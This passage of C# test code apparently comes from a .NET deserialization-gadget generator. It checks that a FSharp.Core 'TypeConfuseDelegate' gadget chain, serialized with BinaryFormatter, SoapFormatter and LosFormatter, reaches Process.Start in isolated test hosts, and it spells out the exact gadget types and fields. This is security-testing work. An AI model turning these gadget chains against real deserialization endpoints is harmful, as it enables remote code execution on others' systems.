                    "duplicate dependency identity", delegate(string applicationDirectory)
                    {
                        File.AppendAllText(Path.Combine(applicationDirectory,
                                Clr2SelfTestDependency.ManifestFileName),
                            TcdFSharpTargetIdentity + "\tFSharp.Core.net20.dll"
                                + Environment.NewLine,
                            new UTF8Encoding(false));
                    }),
                new TcdFSharpDependencyTamperCase("undeclared-file",
                    "undeclared dependency file", delegate(string applicationDirectory)
                    {
                        File.Copy(product, Path.Combine(Path.Combine(applicationDirectory,
                            Clr2SelfTestDependency.DirectoryName), "undeclared.dll"), false);
                    }),
            };
            var dependencies = new[]
            {
                new Clr2SelfTestDependency(source, TcdFSharpTargetIdentity,
                    "FSharp.Core.net20.dll"),
            };

            string legacyChild = LegacyClrChild.EnsureBuilt(LegacyClrLane.All[0]);
            AssertTrue(legacyChild != null,
                "the child-side dependency audit CLR2 child builds: "
                    + LegacyClrChild.LastError);
            if (legacyChild == null) return;

            try
            {
                foreach (TcdFSharpDependencyTamperCase item in cases)
                {
                    AssertTcdFSharpShippedHostRejectsTamper(item, dependencies);
                    string missingPayload = TestArtifactPath("tcd_fsharp_tamper_legacy_"
                        + item.Name + "_" + Guid.NewGuid().ToString("N") + ".bin");
                    SafeDelete(missingPayload);
                    string output = LegacyClrChild.RunWithStagedDependencyMutationForTest(
                        legacyChild, Formatters.BinaryFormatter, missingPayload,
                        MarkerWaitMs, dependencies, item.Mutate);
                    AssertTcdFSharpDependencyTamperOutput(output, item,
                        "LEGACY CLR2 child");
                }
            }
            finally { LegacyClrChild.Cleanup(); }
        }

        private static void AssertTcdFSharpShippedHostRejectsTamper(
            TcdFSharpDependencyTamperCase item,
            IEnumerable<Clr2SelfTestDependency> dependencies)
        {
            string sourceHost = Clr2SelfTest.HostPath();
            string runDirectory = TestArtifactPath("tcd_fsharp_tamper_host_"
                + item.Name + "_" + Guid.NewGuid().ToString("N"));
            string host = Path.Combine(runDirectory, Path.GetFileName(sourceHost));
            string missingPayload = Path.Combine(runDirectory, "must-not-be-read.bin");
            Directory.CreateDirectory(runDirectory);
            try
            {
                File.Copy(sourceHost, host, false);
                File.Copy(sourceHost + ".config", host + ".config", false);
                Clr2SelfTestDependency.StageAll(dependencies, runDirectory);
                item.Mutate(runDirectory);

                string output;
                int exitCode;
                bool finished = RunTcdFSharpChild(host,
                    "--deserialize " + Formatters.BinaryFormatter + " "
                        + QuoteTcdFSharpProcessArgument(missingPayload) + " --input raw",
                    runDirectory, MarkerWaitMs, out output, out exitCode);
                AssertTrue(finished,
                    "shipped CLR2 host exits for " + item.Name + " tampering");
                AssertEqual(4, exitCode,
                    "shipped CLR2 host rejects " + item.Name
                        + " before deserialization: " + output);
                AssertTcdFSharpDependencyTamperOutput(output, item,
                    "shipped CLR2 host");
            }
            finally { SafeDeleteDir(runDirectory); }
        }

        private static void AssertTcdFSharpDependencyTamperOutput(string output,
            TcdFSharpDependencyTamperCase item, string child)
        {
            AssertTrue(LegacyReportsClr2(output),
                child + " " + item.Name + " audit ran on CLR2");
            AssertTrue(TcdFSharpOutputHasLine(output, "done=1"),
                child + " " + item.Name + " audit completed: " + output);
            AssertTrue(output.IndexOf("error=dependency validation failed:",
                    StringComparison.Ordinal) >= 0
                && output.IndexOf(item.ExpectedError, StringComparison.Ordinal) >= 0,
                child + " rejects " + item.Name + " precisely: " + output);
            AssertTrue(output.IndexOf("payloadBytes=", StringComparison.Ordinal) < 0
                && output.IndexOf("could not read payload", StringComparison.Ordinal) < 0,
                child + " rejects " + item.Name + " before opening the payload");
        }

        private static string TcdFSharpStagedDependencyPath(string applicationDirectory)
        {
            return Path.Combine(Path.Combine(applicationDirectory,
                Clr2SelfTestDependency.DirectoryName), "FSharp.Core.net20.dll");
        }

        private sealed class TcdFSharpDependencyTamperCase
        {
            internal readonly string Name;
            internal readonly string ExpectedError;
            internal readonly Action<string> Mutate;

            internal TcdFSharpDependencyTamperCase(string name, string expectedError,
                Action<string> mutate)
            {
                Name = name;
                ExpectedError = expectedError;
                Mutate = mutate;
            }
        }

        private static void AssertTcdFSharpExactLocalStagingProof()
        {
            const string label = "FSharp.Core exact-local CLR2 staging proof";
            if (!TestEnvironment.CanRun(TestEnvironment.Clr2Runtime, label)) return;
            if (!TcdFSharpDependencyIsAvailable(label)) return;
            if (!TcdFSharpDependencyIsNotAmbient(label)) return;

            using (FireTarget fire = FireBackend.Create(
                "tcd_fsharp_exact_local_staging"))
            {
                RunResult generated = GenerateTcdFSharp(
                    Formatters.BinaryFormatter, false, fire.Command, true, false);
                AssertTrue(generated.Success,
                    label + " payload generates: " + generated.ErrorMessage);
                if (!generated.Success) return;
                Clr2SelfTestResult result = RunTcdFSharpClr2(generated,
                    Formatters.BinaryFormatter, Clr2SelfTestArchitecture.Default);
                AssertTcdFSharpExactLocalDependencyLedger(result.Output, label);
                AssertTrue(fire.Wait(MarkerWaitMs),
                    label + " reaches the test-owned process sink: " + fire.Describe());
            }
        }

        private static void AssertTcdFSharpTargetAssemblyShape(string source)
        {
            Assembly target = Assembly.ReflectionOnlyLoadFrom(source);
            AssertEqual(TcdFSharpTargetIdentity, target.FullName,
                "the target metadata probe reads the exact net20 assembly");
            Type fromFunctions = AssertTcdFSharpTargetType(target,
                TcdFSharpFromFunctions, 1, new[] { "hash", "eq" });
            Type fromConverter = AssertTcdFSharpTargetType(target,
                TcdFSharpFromConverter, 2, new[] { "f" });
            Type adapt = AssertTcdFSharpTargetType(target,
                TcdFSharpAdapt, 3, new[] { "f" });
            Type invoke = AssertTcdFSharpTargetType(target,
                TcdFSharpInvoke, 3, new[] { "f", "t" });
            Type binaryDynamic = AssertTcdFSharpTargetType(target,
                TcdFSharpBinaryDynamic, 3, new[] { "minfo" });
            if (fromFunctions != null)
                AssertTcdFSharpFromFunctionsFields(fromFunctions);
            if (fromConverter != null)
                AssertTcdFSharpFromConverterField(fromConverter);
            if (adapt != null)
                AssertTcdFSharpAdaptField(adapt);
            if (invoke != null)
                AssertTcdFSharpInvokeFields(invoke);
            if (binaryDynamic != null)
                AssertTcdFSharpBinaryDynamicField(binaryDynamic);

            AssemblyName[] references = target.GetReferencedAssemblies();
            AssertEqual(2, references.Length,
                "the target FSharp.Core has only its measured CLR2 framework references");
            var referenceNames = new HashSet<string>(StringComparer.Ordinal);
            foreach (AssemblyName reference in references)
                referenceNames.Add(reference.FullName);
            AssertTrue(referenceNames.Contains("mscorlib, Version=2.0.0.0, "
                + "Culture=neutral, PublicKeyToken=b77a5c561934e089"),
                "the target references mscorlib 2.0 exactly");
            AssertTrue(referenceNames.Contains("System, Version=2.0.0.0, "
                + "Culture=neutral, PublicKeyToken=b77a5c561934e089"),
                "the target references System 2.0 exactly");
        }

        private static Type AssertTcdFSharpTargetType(Assembly target,
            string typeName, int genericArity, string[] expectedFields)
        {
            Type type = target.GetType(typeName, false);
            AssertTrue(type != null && type.IsSerializable,
                "the target exposes serializable type " + typeName);
            if (type == null) return null;
            AssertTrue(type.IsGenericTypeDefinition,
                typeName + " is the exact open generic target definition");
            AssertEqual(genericArity, type.GetGenericArguments().Length,
                typeName + " has exact generic arity " + genericArity);
            FieldInfo[] fields = type.GetFields(BindingFlags.Instance
                | BindingFlags.Public | BindingFlags.NonPublic
                | BindingFlags.DeclaredOnly);
            AssertEqual(expectedFields.Length, fields.Length,
                typeName + " has the exact declared field count");
            var names = new HashSet<string>(StringComparer.Ordinal);
            foreach (FieldInfo field in fields) names.Add(field.Name);
            foreach (string expected in expectedFields)
                AssertTrue(names.Contains(expected),
                    typeName + " declares field " + expected);
            return type;
        }

        private static void AssertTcdFSharpFromFunctionsFields(Type type)
        {
            AssertEqual("System.Object", type.BaseType.FullName,
                TcdFSharpFromFunctions + " base type");
            Type t = type.GetGenericArguments()[0];
            Type hash = TcdFSharpField(type, "hash").FieldType;
            Type[] hashArgs = AssertTcdFSharpGenericType(hash,
                "Microsoft.FSharp.Core.FSharpFunc`2", 2,
                TcdFSharpFromFunctions + ".hash");
            AssertTrue(hashArgs[0] == t && hashArgs[1].FullName == "System.Int32",
                TcdFSharpFromFunctions
                    + ".hash is exactly FSharpFunc<T,System.Int32>");

            Type eq = TcdFSharpField(type, "eq").FieldType;
            Type[] eqArgs = AssertTcdFSharpGenericType(eq,
                "Microsoft.FSharp.Core.OptimizedClosures+FSharpFunc`3", 3,
                TcdFSharpFromFunctions + ".eq");
            AssertTrue(eqArgs[0] == t && eqArgs[1] == t
                && eqArgs[2].FullName == "System.Boolean",
                TcdFSharpFromFunctions
                    + ".eq is exactly FSharpFunc<T,T,System.Boolean>");
        }

        private static void AssertTcdFSharpFromConverterField(Type type)
        {
            Type[] parameters = type.GetGenericArguments();
            Type[] baseArgs = AssertTcdFSharpGenericType(type.BaseType,
                "Microsoft.FSharp.Core.FSharpFunc`2", 2,
                TcdFSharpFromConverter + " base function");
            Type field = TcdFSharpField(type, "f").FieldType;
            Type[] fieldArgs = AssertTcdFSharpGenericType(field,
                "System.Converter`2", 2, TcdFSharpFromConverter + ".f");
            AssertTrue(baseArgs[0] == parameters[0]
                && baseArgs[1] == parameters[1]
                && fieldArgs[0] == parameters[0]
                && fieldArgs[1] == parameters[1],
                TcdFSharpFromConverter
                    + " extends FSharpFunc<T,R> and carries Converter<T,R>");
        }

        private static void AssertTcdFSharpAdaptField(Type type)
        {
            Type[] parameters = type.GetGenericArguments();
            Type[] baseArgs = AssertTcdFSharpGenericType(type.BaseType,
                "Microsoft.FSharp.Core.OptimizedClosures+FSharpFunc`3", 3,
                TcdFSharpAdapt + " base function");
            Type outer = TcdFSharpField(type, "f").FieldType;
            Type[] outerArgs = AssertTcdFSharpGenericType(outer,
                "Microsoft.FSharp.Core.FSharpFunc`2", 2,
                TcdFSharpAdapt + ".f outer function");
            Type[] innerArgs = AssertTcdFSharpGenericType(outerArgs[1],
                "Microsoft.FSharp.Core.FSharpFunc`2", 2,
                TcdFSharpAdapt + ".f curried result");
            AssertTrue(baseArgs[0] == parameters[0]
                && baseArgs[1] == parameters[1]
                && baseArgs[2] == parameters[2]
                && outerArgs[0] == parameters[0]
                && innerArgs[0] == parameters[1]
                && innerArgs[1] == parameters[2],
                TcdFSharpAdapt
                    + ".f is exactly FSharpFunc<T1,FSharpFunc<T2,R>>");
        }

        private static void AssertTcdFSharpInvokeFields(Type type)
        {
            Type[] parameters = type.GetGenericArguments();
            Type[] baseArgs = AssertTcdFSharpGenericType(type.BaseType,
                "Microsoft.FSharp.Core.FSharpFunc`2", 2,
                TcdFSharpInvoke + " base function");
            Type[] functionArgs = AssertTcdFSharpGenericType(
                TcdFSharpField(type, "f").FieldType,
                "Microsoft.FSharp.Core.OptimizedClosures+FSharpFunc`3", 3,
                TcdFSharpInvoke + ".f");
            AssertTrue(baseArgs[0] == parameters[0]
                && baseArgs[1] == parameters[1]
                && functionArgs[0] == parameters[2]
                && functionArgs[1] == parameters[0]
                && functionArgs[2] == parameters[1]
                && TcdFSharpField(type, "t").FieldType == parameters[2],
                TcdFSharpInvoke
                    + " closes f(t,u) as a one-argument FSharpFunc<T2,TResult>");
        }

        private static void AssertTcdFSharpBinaryDynamicField(Type type)
        {
            Type[] parameters = type.GetGenericArguments();
            Type[] baseArgs = AssertTcdFSharpGenericType(type.BaseType,
                "Microsoft.FSharp.Core.OptimizedClosures+FSharpFunc`3", 3,
                TcdFSharpBinaryDynamic + " base function");
            AssertTrue(baseArgs[0] == parameters[0]
                && baseArgs[1] == parameters[1]
                && baseArgs[2] == parameters[2],
                TcdFSharpBinaryDynamic
                    + " is exactly FSharpFunc3<T,TResult,V>");
            AssertEqual("System.Reflection.MethodInfo",
                TcdFSharpField(type, "minfo").FieldType.FullName,
                TcdFSharpBinaryDynamic + ".minfo type");
        }

        private static FieldInfo TcdFSharpField(Type type, string fieldName)
        {
            FieldInfo field = type.GetField(fieldName, BindingFlags.Instance
                | BindingFlags.Public | BindingFlags.NonPublic
                | BindingFlags.DeclaredOnly);
            AssertTrue(field != null, type.FullName + " declares field " + fieldName);
            return field;
        }

        private static Type[] AssertTcdFSharpGenericType(Type type,
            string expectedDefinition, int expectedArity, string message)
        {
            AssertTrue(type != null && type.IsGenericType,
                message + " is a constructed generic type");
            if (type == null || !type.IsGenericType) return new Type[expectedArity];
            Type definition = type.GetGenericTypeDefinition();
            AssertEqual(expectedDefinition, definition.FullName,
                message + " generic definition");
            Type[] arguments = type.GetGenericArguments();
            AssertEqual(expectedArity, arguments.Length, message + " generic arity");
            return arguments;
        }

        private static void AssertTcdFSharpMissingAndWrongDependencyNegatives()
        {
            const string label = "FSharp.Core missing/wrong-version CLR2 negatives";
            if (!TestEnvironment.CanRun(TestEnvironment.Clr2Runtime, label)) return;
            if (!TcdFSharpDependencyIsNotAmbient(label)) return;

            string missingExecutable = "ysonet_tcd_fsharp_dependency_"
                + Guid.NewGuid().ToString("N") + ".exe";
            RunResult generated = GenerateTcdFSharp(Formatters.BinaryFormatter, false,
                missingExecutable + " argument", true, false);
            AssertTrue(generated.Success,
                "the dependency-negative payload generates: " + generated.ErrorMessage);
            if (!generated.Success) return;

            string child = LegacyClrChild.EnsureBuilt(LegacyClrLane.All[0]);
            AssertTrue(child != null,
                "the dependency-negative CLR2 child builds: " + LegacyClrChild.LastError);
            if (child == null) return;

            string payloadFile = TestArtifactPath("tcd_fsharp_dependency_negative.bin");
            try
            {
                File.WriteAllBytes(payloadFile, Bytes(generated.Raw));
                string missing = LegacyClrChild.Run(child,
                    Formatters.BinaryFormatter, payloadFile, null, false,
                    MarkerWaitMs, new Clr2SelfTestDependency[0]);
                AssertTrue(LegacyReportsClr2(missing),
                    "the missing-dependency negative really ran on CLR2");
                string missingReason = ClassifyLegacyNoFire(missing);
                AssertEqual(LegacyReasonAssemblyAbsent,
                    missingReason,
                    "missing FSharp.Core 2.3 is classified target-assembly-absent");
                AssertTrue(missing.IndexOf(TcdFSharpTargetIdentity,
                    StringComparison.Ordinal) >= 0,
                    "the missing-dependency error names the exact requested identity");

                Assembly toolAssembly = null;
                foreach (Assembly loaded in AppDomain.CurrentDomain.GetAssemblies())
                    if (string.Equals(loaded.FullName, TcdFSharpToolIdentity,
                        StringComparison.Ordinal)) { toolAssembly = loaded; break; }
                AssertTrue(toolAssembly != null,
                    "the wrong-version negative can identify tool-side FSharp.Core");
                if (toolAssembly == null) return;
                string toolPath = toolAssembly.Location;
                string wrong = LegacyClrChild.Run(child,
                    Formatters.BinaryFormatter, payloadFile, null, false,
                    MarkerWaitMs, new[]
                    {
                        new Clr2SelfTestDependency(toolPath,
                            TcdFSharpToolIdentity, "FSharp.Core.net40.dll"),
                    });
                AssertTrue(LegacyReportsClr2(wrong),
                    "the wrong-version dependency negative really ran on CLR2");
                AssertEqual(LegacyReasonAssemblyAbsent,
                    ClassifyLegacyNoFire(wrong),
                    "wrong FSharp.Core 4.3 is classified target-assembly-absent");
                AssertTrue(wrong.IndexOf("dependencyLoaded=" + TcdFSharpToolIdentity,
                    StringComparison.Ordinal) < 0
                    && wrong.IndexOf("loaded=FSharp.Core|4.3.1.0|",
                        StringComparison.Ordinal) < 0,
                    "the exact resolver never falls back to the staged wrong version");
            }
            finally
            {
                SafeDelete(payloadFile);
                LegacyClrChild.Cleanup();
            }
        }

        private static void TypeConfuseDelegateFSharpRuntimeContract()
        {
            foreach (string formatter in new[]
            {
                Formatters.BinaryFormatter,
                Formatters.SoapFormatter,
                Formatters.LosFormatter,
            })
            {
                foreach (bool minify in new[] { false, true })
                {
                    string cell = formatter + (minify ? " minified" : " raw");
                    using (FireTarget inert = FireBackend.Create("tcd_fsharp_inert_"
                        + formatter + (minify ? "_min" : "_raw")))
                    {
                        RunResult generated = GenerateTcdFSharp(formatter, minify,
                            inert.Command, true, false);
                        AssertTrue(generated.Success,
                            cell + " inert generation succeeds: " + generated.ErrorMessage);
                        AssertTrue(!inert.Wait(300),
                            cell + " generation alone does not start a process");
                    }
                }
            }

            AssertTcdFSharpExactLocalStagingProof();

            const string runtimeRow =
                "FSharp equality-comparer CLR2 BF/Soap/Los raw/minified effects";
            if (!TcdFSharpDependencyIsAvailable(runtimeRow)) return;

            // The installed CLR4 target must remain isolated from this test process, which
            // already loaded the tool-side FSharp.Core 4.3 assembly. A fresh copy of the
            // shipped current-runtime host consumes the same exact manifest as the CLR2
            // hosts, so the child ledger proves it resolved only exact FSharp.Core 2.3.
            foreach (string formatter in new[]
            {
                Formatters.BinaryFormatter,
                Formatters.SoapFormatter,
                Formatters.LosFormatter,
            })
            {
                foreach (bool minify in new[] { false, true })
                {
                    string cell = "current CLR " + formatter
                        + (minify ? " minified" : " raw");
                    using (FireTarget fire = FireBackend.Create("tcd_fsharp_clr4_"
                        + formatter + (minify ? "_min" : "_raw")))
                    {
                        RunResult generated = GenerateTcdFSharp(formatter, minify,
                            fire.Command, true, false);
                        AssertTrue(generated.Success,
                            cell + " generates: " + generated.ErrorMessage);
                        if (!generated.Success) continue;
                        TcdFSharpClr4Result current = RunTcdFSharpClr4(
                            Bytes(generated.Raw), formatter);
                        AssertTrue(current.RuntimeVersion != null
                            && current.RuntimeVersion.StartsWith("4.0.30319",
                                StringComparison.Ordinal),
                            cell + " runs on the installed CLR4: " + current.Output);
                        AssertTcdFSharpCurrentDependencyLedger(current.Output, cell);
                        AssertTrue(fire.Wait(MarkerWaitMs),
                            cell + " reaches the test-owned process sink: "
                                + fire.Describe());
                        RuntimeBuild.RecordFired(TcdFSharpGadget);
                    }
                }
            }

            // SOAP has a formatter-specific 3.5 floor: its direct root is
            // HashSet<string> from System.Core 3.5. The child load ledger is the runtime
            // proof that this is the 3.5 surface, not merely another CLR2 process.
            if (TestEnvironment.CanRun(TestEnvironment.Clr2Runtime,
                "FSharp equality-comparer SoapFormatter .NET 3.5 effects"))
            {
                foreach (bool minify in new[] { false, true })
                {
                    string cell = "SoapFormatter .NET 3.5"
                        + (minify ? " minified" : " raw");
                    using (FireTarget fire = FireBackend.Create("tcd_fsharp_effect_soap"
                        + (minify ? "_min" : "_raw")))
                    {
                        RunResult generated = GenerateTcdFSharp(
                            Formatters.SoapFormatter, minify,
                            fire.Command, true, false);
                        AssertTrue(generated.Success,
                            cell + " generates: " + generated.ErrorMessage);
                        if (!generated.Success) continue;
                        Clr2SelfTestResult result = RunTcdFSharpClr2(generated,
                            Formatters.SoapFormatter,
                            Clr2SelfTestArchitecture.Default);
                        AssertTcdFSharpDependencyLedger(result, cell);
                        AssertTcdFSharpSoapFrameworkLedger(result.Output, cell);
                        AssertTrue(fire.Wait(MarkerWaitMs),
                            cell + " reaches the test-owned process sink: "
                                + fire.Describe());
                        RuntimeBuild.RecordFired(TcdFSharpGadget,
                            RuntimeVersion.NetFx35);
                    }
                }
            }

            // BinaryFormatter is the primary graph. Run both writers in explicitly built
            // 32-bit and 64-bit CLR2 hosts; a PE platform flag is not runtime evidence, so
            // each architecture has its own directly probed capability token.
            foreach (TcdFSharpArchitectureCell architecture in new[]
            {
                new TcdFSharpArchitectureCell(TestEnvironment.Clr2X86,
                    Clr2SelfTestArchitecture.X86, 32, "x86"),
                new TcdFSharpArchitectureCell(TestEnvironment.Clr2X64,
                    Clr2SelfTestArchitecture.X64, 64, "x64"),
            })
            {
                string architectureRow = "FSharp equality-comparer BinaryFormatter "
                    + architecture.Label + " effects";
                if (!TestEnvironment.CanRun(architecture.Capability,
                    architectureRow)) continue;
                foreach (bool minify in new[] { false, true })
                {
                    string cell = "BinaryFormatter " + architecture.Label
                        + (minify ? " minified" : " raw");
                    using (FireTarget fire = FireBackend.Create("tcd_fsharp_effect_"
                        + architecture.Label + (minify ? "_min" : "_raw")))
                    {
                        RunResult generated = GenerateTcdFSharp(
                            Formatters.BinaryFormatter, minify,
                            fire.Command, true, false);
                        AssertTrue(generated.Success,
                            cell + " generates: " + generated.ErrorMessage);
                        if (!generated.Success) continue;
                        Clr2SelfTestResult result = RunTcdFSharpClr2(
                            generated, Formatters.BinaryFormatter,
                            architecture.Architecture);
                        AssertEqual(architecture.Bitness, result.ProcessBitness,
                            cell + " runs in the requested process architecture");
                        AssertTcdFSharpDependencyLedger(result, cell);
                        AssertTrue(fire.Wait(MarkerWaitMs),
                            cell + " reaches the test-owned process sink: "
                                + fire.Describe());
                        RuntimeBuild.RecordFired(TcdFSharpGadget, RuntimeVersion.NetFx20);
                    }
                }

                // With equal keys, the Dictionary eventually rejects a duplicate. The
                // important contract is that equality reaches the closed Process.Start first.
                // A unique nonexistent executable makes that observation harmless and exact:
                // Win32Exception is evidence of the Process.Start call, whereas a delegate
                // bind failure or early duplicate check produces a different exception.
                string missingExecutable = "ysonet_equal_tcd_fsharp_"
                    + Guid.NewGuid().ToString("N") + ".exe";
                RunResult equal = GenerateTcdFSharp(Formatters.BinaryFormatter,
                    false, missingExecutable + " " + missingExecutable, true, false);
                AssertTrue(equal.Success,
                    "equal-key " + architecture.Label + " payload generates: "
                        + equal.ErrorMessage);
                if (equal.Success)
                {
                    Clr2SelfTestResult result = RunTcdFSharpClr2(equal,
                        Formatters.BinaryFormatter, architecture.Architecture);
                    AssertTcdFSharpDependencyLedger(result,
                        "equal-key BinaryFormatter " + architecture.Label);
                    AssertTrue(result.DeserializationError != null
                        && result.DeserializationError.IndexOf("Win32Exception",
                            StringComparison.Ordinal) >= 0,
                        "equal-key " + architecture.Label
                            + " reaches Process.Start before duplicate-key handling: "
                            + result.DeserializationError);
                }
            }

            // LosFormatter and SoapFormatter both use the product's isolated CLR2 -t route.
            // This proves the generator selects the legacy victim and stages exact
            // FSharp.Core itself; SOAP additionally loads its System.Core 3.5 trigger.
            if (!TestEnvironment.CanRun(TestEnvironment.Clr2Runtime,
                "FSharp equality-comparer product self-test effects")) return;
            foreach (string formatter in new[]
            {
                Formatters.LosFormatter,
                Formatters.SoapFormatter,
            })
            {
                foreach (bool minify in new[] { false, true })
                {
                    string cell = formatter + (minify ? " minified" : " raw");
                    using (FireTarget fire = FireBackend.Create(
                        "tcd_fsharp_selftest_" + formatter
                            + (minify ? "_min" : "_raw")))
                    {
                        RunResult result = GenerateTcdFSharp(formatter,
                            minify, fire.Command, true, true);
                        AssertTrue(result.Success,
                            cell + " product CLR2 self-test launches: "
                                + result.ErrorMessage);
                        AssertTrue(fire.Wait(MarkerWaitMs),
                            cell + " reaches the test-owned process sink through local -t: "
                                + fire.Describe());
                        RuntimeBuild.RecordFired(TcdFSharpGadget,
                            formatter == Formatters.SoapFormatter
                                ? RuntimeVersion.NetFx35 : RuntimeVersion.NetFx20);
                    }
                }
            }
        }

        private static Clr2SelfTestResult RunTcdFSharpClr2(RunResult generated,
            string formatter, Clr2SelfTestArchitecture architecture)
        {
            return Clr2SelfTest.Run(Bytes(generated.Raw), formatter,
                new[]
                {
                    new Clr2SelfTestDependency(
                        TcdFSharpDependencyPath(),
                        TcdFSharpTargetIdentity, "FSharp.Core.net20.dll"),
                }, architecture);
        }

        private static TcdFSharpClr4Result RunTcdFSharpClr4(byte[] payload,
            string formatter)
        {
            string productDirectory = Path.GetDirectoryName(
                typeof(GenericGenerator).Assembly.Location);
            string sourceHost = Path.Combine(productDirectory,
                "ysonet.Clr4TestHost.exe");
            string sourceConfig = sourceHost + ".config";
            AssertTrue(File.Exists(sourceHost) && File.Exists(sourceConfig),
                "the shipped current-CLR host and config exist beside ysonet.exe");

            string runDirectory = TestArtifactPath("tcd_fsharp_clr4_"
                + Guid.NewGuid().ToString("N"));
            string host = Path.Combine(runDirectory, Path.GetFileName(sourceHost));
            string payloadFile = Path.Combine(runDirectory, "payload.bin");
            Directory.CreateDirectory(runDirectory);
            try
            {
                File.Copy(sourceHost, host, false);
                File.Copy(sourceConfig, host + ".config", false);
                Clr2SelfTestDependency.StageAll(new[]
                {
                    new Clr2SelfTestDependency(
                        TcdFSharpDependencyPath(),
                        TcdFSharpTargetIdentity, "FSharp.Core.net20.dll"),
                }, runDirectory);
                File.WriteAllBytes(payloadFile, payload);

                string output;
                int exitCode;
                bool finished = RunTcdFSharpChild(host,
                    "--deserialize " + formatter + " "
                        + QuoteTcdFSharpProcessArgument(payloadFile) + " --input raw",
                    runDirectory, 30000, out output, out exitCode);
                AssertTrue(finished,
                    "the isolated current-CLR FSharp child exits within 30 seconds");
                AssertEqual(0, exitCode,
                    "the isolated current-CLR FSharp child exits successfully: " + output);
                AssertTrue(TcdFSharpOutputHasLine(output, "done=1"),
                    "the isolated current-CLR FSharp child reports completion: " + output);
                return new TcdFSharpClr4Result
                {
                    RuntimeVersion = TcdFSharpOutputValue(output, "clr="),
                    Output = output,
                    ExitCode = exitCode,
                };
            }
            finally { SafeDeleteDir(runDirectory); }
        }

        private static bool RunTcdFSharpChild(string executable, string arguments,
            string workingDirectory, int timeoutMs, out string output, out int exitCode)
        {
            var text = new StringBuilder();
            exitCode = -1;
            var start = new ProcessStartInfo(executable, arguments)
            {
                UseShellExecute = false,
                RedirectStandardOutput = true,
                RedirectStandardError = true,
                CreateNoWindow = true,
                WorkingDirectory = workingDirectory,
            };
            using (var process = new Process())
            {
                process.StartInfo = start;
                DataReceivedEventHandler collect = delegate(object sender,
                    DataReceivedEventArgs e)
                {
                    if (e.Data != null) lock (text) text.AppendLine(e.Data);
                };
                process.OutputDataReceived += collect;
                process.ErrorDataReceived += collect;
                process.Start();
                process.BeginOutputReadLine();
                process.BeginErrorReadLine();
                if (!process.WaitForExit(timeoutMs))
                {
                    try { process.Kill(); } catch { }
                    lock (text) output = text.ToString();
                    return false;
                }
                process.WaitForExit();
                exitCode = process.ExitCode;
            }
            lock (text) output = text.ToString();
            return true;
        }

        private static string QuoteTcdFSharpProcessArgument(string value)
        {
            if ((value ?? "").IndexOf('"') >= 0)
                throw new ArgumentException(
                    "A focused FSharp child path cannot contain a quote.", "value");
            return "\"" + (value ?? "") + "\"";
        }

        private static string TcdFSharpOutputValue(string output, string prefix)
        {
            foreach (string raw in (output ?? "").Split('\n'))
            {
                string line = raw.Trim();
                if (line.StartsWith(prefix, StringComparison.Ordinal))
                    return line.Substring(prefix.Length).Trim();
            }
            return null;
        }

        private static bool TcdFSharpOutputHasLine(string output, string expected)
        {
            foreach (string raw in (output ?? "").Split('\n'))
                if (string.Equals(raw.Trim(), expected, StringComparison.Ordinal))
                    return true;
            return false;
        }

        private static void AssertTcdFSharpCurrentDependencyLedger(
            string output, string cell)
        {
            AssertTcdFSharpDependencyLedger(output, cell);
        }

        private static void AssertTcdFSharpSoapFrameworkLedger(
            string output, string cell)
        {
            AssertTrue(TcdFSharpOutputHasLine(output,
                    "loaded=System.Core, Version=3.5.0.0, Culture=neutral, "
                        + "PublicKeyToken=b77a5c561934e089|gac"),
                cell + " loads the exact System.Core 3.5 HashSet implementation: "
                    + output);
        }

        private sealed class TcdFSharpClr4Result
        {
            internal string RuntimeVersion;
            internal string Output;
            internal int ExitCode;
        }

        private static void AssertTcdFSharpDependencyLedger(
            Clr2SelfTestResult result, string cell)
        {
            AssertTcdFSharpDependencyLedger(result.Output, cell);
        }

        private static void AssertTcdFSharpDependencyLedger(
            string output, string cell)
        {
            string exactLocal = "dependencyLoaded=" + TcdFSharpTargetIdentity + "|local";
            string exactGac = "dependencyLoaded=" + TcdFSharpTargetIdentity + "|gac";
            bool dependencyLocal = TcdFSharpOutputHasLine(output, exactLocal);
            bool dependencyGac = TcdFSharpOutputHasLine(output, exactGac);
            AssertTrue(dependencyLocal || dependencyGac,
                cell + " loaded the exact FSharp.Core 2.3 dependency: " + output);

            bool fullLedgerLocal = TcdFSharpOutputHasLine(output,
                "loaded=" + TcdFSharpTargetIdentity + "|local");
            bool fullLedgerGac = TcdFSharpOutputHasLine(output,
                "loaded=" + TcdFSharpTargetIdentity + "|gac");
            AssertTrue(fullLedgerLocal || fullLedgerGac,
                cell + " full load ledger contains exact FSharp.Core 2.3: " + output);

            AssertTrue(output.IndexOf("loaded="
                + TcdFSharpToolIdentity, StringComparison.Ordinal) < 0,
                cell + " did not load the tool-side FSharp.Core assembly");
            AssertTrue(output.IndexOf("dependencyMissing="
                + TcdFSharpTargetIdentity, StringComparison.Ordinal) < 0,
                cell + " dependency ledger contains no fallback or missing load");
        }

        private static void AssertTcdFSharpExactLocalDependencyLedger(
            string output, string cell)
        {
            AssertTcdFSharpDependencyLedger(output, cell);
            AssertTrue(TcdFSharpOutputHasLine(output,
                    "dependencyLoaded=" + TcdFSharpTargetIdentity + "|local")
                && TcdFSharpOutputHasLine(output,
                    "loaded=" + TcdFSharpTargetIdentity + "|local"),
                cell + " proves the exact staged assembly won the bind locally: "
                    + output);
        }

        private sealed class TcdFSharpArchitectureCell
        {
            internal readonly string Capability;
            internal readonly Clr2SelfTestArchitecture Architecture;
            internal readonly int Bitness;
            internal readonly string Label;

            internal TcdFSharpArchitectureCell(string capability,
                Clr2SelfTestArchitecture architecture, int bitness, string label)
            {
                Capability = capability;
                Architecture = architecture;
                Bitness = bitness;
                Label = label;
            }
        }

        private static void AssertTcdFSharpInputPair(string command, bool rawCommand,
            string executable, string arguments, string branch)
        {
            RunResult binary = GenerateTcdFSharp(Formatters.BinaryFormatter,
                false, command, rawCommand, false);
            AssertTrue(binary.Success,
                branch + " BinaryFormatter generates: " + binary.ErrorMessage);
            if (binary.Success)
            {
                TcdFSharpDictionaryCapture root = CaptureTcdFSharpGraph(
                    TcdFSharpBinaryGraph(Formatters.BinaryFormatter, binary.Raw));
                AssertTcdFSharpDictionaryPair(root, executable, arguments,
                    branch + " BinaryFormatter");
            }

            RunResult soap = GenerateTcdFSharp(Formatters.SoapFormatter,
                false, command, rawCommand, false);
            AssertTrue(soap.Success,
                branch + " SoapFormatter generates: " + soap.ErrorMessage);
            if (soap.Success)
                AssertTcdFSharpSoapGraph(Encoding.UTF8.GetString(Bytes(soap.Raw)),
                    executable, arguments, branch + " SoapFormatter");
